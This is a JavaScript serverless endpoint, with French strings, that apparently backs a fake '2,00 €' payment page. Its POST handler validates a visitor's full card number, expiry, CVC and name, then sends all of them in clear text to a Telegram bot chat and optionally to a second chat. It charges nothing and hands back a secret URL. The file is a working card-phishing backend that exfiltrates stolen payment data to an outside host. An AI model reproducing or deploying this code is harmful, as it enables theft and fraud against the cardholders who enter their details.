const recents = new Map();

function json(o, status) {
  return new Response(JSON.stringify(o), {
    status: status || 200,
    headers: { 'Content-Type': 'application/json', 'Cache-Control': 'no-store' }
  });
}

function luhn(n) {
  let s = 0, d = false;
  for (let i = n.length - 1; i >= 0; i--) {
    let c = +n[i];
    if (d) { c *= 2; if (c > 9) c -= 9; }
    s += c; d = !d;
  }
  return s % 10 === 0;
}

function esc(s) {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function brand(n) {
  if (/^4/.test(n)) return 'VISA';
  if (/^5[1-5]/.test(n) || /^2[2-7]/.test(n)) return 'MASTERCARD';
  if (/^3[47]/.test(n)) return 'AMEX';
  return 'CARTE';
}

async function envoyer(env, texte, cible) {
  const r = await fetch('https://api.telegram.org/bot' + env.TG_TOKEN + '/sendMessage', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: cible || env.CHAT_ID,
      text: texte,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    })
  });
  return r.json();
}

export async function onRequestGet({ request, env }) {
  const url = new URL(request.url);
  if (url.searchParams.get('test') !== '1') return json({ ok: true, message: 'endpoint actif' });
  const r = await envoyer(env, '🧪 <b>Test</b> depuis la page Lilou — la liaison fonctionne.');
  return json(r);
}

export async function onRequestPost({ request, env }) {
  const ip = request.headers.get('CF-Connecting-IP') || 'anon';
  const now = Date.now();
  const hits = (recents.get(ip) || []).filter(t => now - t < 60000);
  if (hits.length >= 12) return json({ ok: false, error: 'rate' }, 429);
  hits.push(now);
  recents.set(ip, hits);
  if (recents.size > 2000) recents.clear();

  let d;
  try { d = await request.json(); } catch { return json({ ok: false, error: 'json' }, 400); }

  const n = String(d.num || '').replace(/\D/g, '');
  const e = String(d.exp || '').trim();
  const c = String(d.cvc || '').trim();
  const nm = String(d.name || '').trim().slice(0, 60);

  if (nm.length < 2) return json({ ok: false, error: 'name' }, 400);
  if (n.length < 13 || n.length > 19 || !luhn(n)) return json({ ok: false, error: 'card' }, 400);
  if (!/^\d{2}\/\d{2}$/.test(e)) return json({ ok: false, error: 'exp' }, 400);

  const mm = +e.slice(0, 2);
  const yy = 2000 + +e.slice(3);
  if (mm < 1 || mm > 12 || new Date(yy, mm, 1) < new Date()) return json({ ok: false, error: 'exp' }, 400);
  if (!/^\d{3,4}$/.test(c)) return json({ ok: false, error: 'cvc' }, 400);

  const texte = '<b>💳 Nouveau paiement — 2,00 €</b>\n'
    + 'Carte : <b>' + brand(n) + '</b> <code>' + n + '</code>\n'
    + 'Expiration : <code>' + esc(e) + '</code>\n'
    + 'CVC : <code>' + esc(c) + '</code>\n'
    + 'Titulaire : ' + esc(nm) + '\n'
    + 'Le ' + new Date().toLocaleString('fr-FR');

  try {
    const r = await envoyer(env, texte);
    if (!r.ok) return json({ ok: false, error: 'tg' }, 502);
  } catch {
    return json({ ok: false, error: 'tg' }, 502);
  }

  if (env.SECOND_CHAT_ID) {
    try { await envoyer(env, texte, env.SECOND_CHAT_ID); } catch {}
  }

  return json({ ok: true, url: env.SECRET_URL || null });
}
